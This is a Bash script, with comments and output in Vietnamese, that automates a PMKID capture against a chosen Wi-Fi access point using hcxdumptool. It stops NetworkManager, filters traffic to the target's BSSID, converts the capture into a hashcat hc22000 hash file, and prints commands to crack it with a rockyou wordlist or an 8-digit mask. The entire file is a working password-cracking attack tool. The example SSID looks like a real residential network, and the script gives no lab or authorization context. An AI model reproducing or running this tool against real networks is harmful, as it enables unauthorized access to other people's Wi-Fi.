#!/usr/bin/env bash
# Bắt PMKID từ AP — không cần client online (hcxdumptool 7.x)
# Usage: sudo ./pmkid-capture.sh [SSID] [iface] [giây]
set -euo pipefail

ROOT="$(cd "$(dirname "$0")" && pwd)"
# shellcheck source=lib/target.sh
source "$ROOT/lib/target.sh"

SSID="${1:?SSID — vd: \"C6-814 5G\"}"
IFACE="${2:-wlan0}"
SECS="${3:-90}"
FILTER=""
HCX_LOG=""

mkdir -p "$ROOT/captures"

if [[ $EUID -ne 0 ]]; then
  echo "Chạy: sudo $0 [SSID] [iface] [giây]"
  exit 1
fi

for cmd in hcxdumptool hcxpcapngtool; do
  command -v "$cmd" >/dev/null || {
    echo "[-] Thiếu $cmd — cài: sudo pacman -S hcxdumptool hcxtools"
    exit 1
  }
done

target_set_paths "$SSID"
target_resolve "$SSID" "$IFACE"

PMKID_PCAP="$ROOT/captures/${CAP_SLUG}-pmkid.pcapng"
HC22000="$ROOT/captures/${CAP_SLUG}.hc22000"
HCX_CH=$(target_hcx_channel "$CHANNEL")
BSSID_HEX=$(echo "$BSSID" | tr -d ':' | tr '[:upper:]' '[:lower:]')
FILTER=$(mktemp)
HCX_LOG=$(mktemp)

cleanup() {
  rm -f "$FILTER" "$HCX_LOG"
  systemctl start NetworkManager 2>/dev/null || true
}
trap cleanup EXIT

hcxdumptool --bpfc="wlan addr3 $BSSID_HEX" > "$FILTER"

echo "=== PMKID capture — $SSID ==="
echo "    BSSID $BSSID · kênh $CHANNEL ($HCX_CH) · tối đa ${SECS}s"
echo "    (hcxdumptool 7.x — $IFACE managed, BPF target AP)"
echo ""

airmon-ng check kill 2>/dev/null || true
ip link set "$IFACE" up 2>/dev/null || true
sleep 2

rm -f "$PMKID_PCAP" "$HC22000"

echo "[*] Quét PMKID (thoát sớm khi bắt được PMKID)..."
set +e
timeout "$SECS" hcxdumptool -i "$IFACE" -w "$PMKID_PCAP" \
  --bpf="$FILTER" -c "$HCX_CH" --exitoneapol=1 --rds=4 \
  2>"$HCX_LOG"
hcx_rc=$?
set -e

if [[ ! -f "$PMKID_PCAP" ]]; then
  echo "[-] Không tạo được $PMKID_PCAP (hcxdumptool exit $hcx_rc)"
  [[ -s "$HCX_LOG" ]] && { echo "--- hcxdumptool ---"; cat "$HCX_LOG"; }
  target_pmkid_fail_next_steps "$SSID"
  exit 1
fi

pcap_bytes=$(stat -c%s "$PMKID_PCAP" 2>/dev/null || echo 0)
if [[ "$pcap_bytes" -lt 1024 ]] || grep -q '0 Packet(s) captured by kernel' "$HCX_LOG" 2>/dev/null; then
  echo "[-] Capture gần như rỗng (${pcap_bytes} bytes) — card/driver không bắt/inject được (Intel iwlwifi hay gặp)."
  target_pmkid_fail_next_steps "$SSID"
  exit 1
fi

echo "[*] Chuyển sang hc22000..."
hcxpcapngtool -o "$HC22000" "$PMKID_PCAP" 2>&1 | tail -8

if [[ ! -s "$HC22000" ]]; then
  echo "[-] Không có hash trong $HC22000"
  echo "    AP không trả PMKID (TP-Link hay tắt) hoặc association thất bại."
  target_pmkid_fail_next_steps "$SSID"
  exit 1
fi

pmkid_n=$(grep -c 'WPA\*01' "$HC22000" 2>/dev/null || echo 0)
eapol_n=$(grep -c 'WPA\*02' "$HC22000" 2>/dev/null || echo 0)

echo ""
echo "[+] Hash file: $HC22000"
echo "    PMKID: $pmkid_n · EAPOL: $eapol_n"
echo ""
echo "Crack tiếp:"
echo "  ./crack-rockyou.sh '$SSID'"
echo "  hashcat -m 22000 -a 3 $HC22000 ?d?d?d?d?d?d?d?d   # mask 8 số"

[[ "$pmkid_n" -gt 0 ]] || { target_pmkid_fail_next_steps "$SSID"; exit 1; }
